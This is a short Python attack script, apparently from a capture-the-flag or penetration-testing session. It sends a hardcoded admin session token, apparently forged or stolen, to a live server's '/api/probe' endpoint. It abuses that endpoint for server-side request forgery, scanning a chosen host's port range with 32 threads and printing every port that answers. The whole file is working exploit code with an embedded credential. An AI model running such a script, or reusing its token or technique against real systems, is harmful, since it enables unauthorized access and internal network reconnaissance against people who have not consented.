import concurrent.futures, urllib.request, urllib.error, json, sys, time
B="http://20.207.193.56:8796"
ADMIN="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6ImRlZmF1bHQifQ.eyJlbWFpbCI6ImFnZW50NzJAZXhhbXBsZS5jb20iLCJyb2xlIjoiYWRtaW4iLCJleHAiOjE3OTgzMTUwNzEsImFkbV9zaWciOiIzMTRjYjI0ZDg0ODcxMzYzODY1YWY2MjMyYTFlZjNjNDEyMjAwOTU5MDVjY2FkMjU2ZTM4YjM2MTQwMTAyOTg5In0.aVBoHB4hdPCUckeO8mstc-U3DcgYIs-9cYw9El-Zzms"
HOST=sys.argv[1]; LO=int(sys.argv[2]); HI=int(sys.argv[3])
def one(p):
    url=f"http://{HOST}:{p}/"
    req=urllib.request.Request(B+"/api/probe", data=json.dumps({"url":url}).encode(),
        headers={"Content-Type":"application/json","Cookie":f"ct_session={ADMIN}"})
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            return p, r.status, r.read().decode(errors="replace")[:300]
    except urllib.error.HTTPError as e:
        return p, e.code, e.read().decode(errors="replace")[:300]
    except Exception as e:
        return p, -1, str(e)[:80]
t=time.time()
with concurrent.futures.ThreadPoolExecutor(max_workers=32) as ex:
    for p,st,b in ex.map(one, range(LO,HI+1), chunksize=8):
        if "Connection refused" in b or "Failed to resolve" in b:
            continue
        print("PORT",p,"outer",st,repr(b[:250]),flush=True)
print("DONE",HOST,LO,HI,"in",round(time.time()-t,1),flush=True)
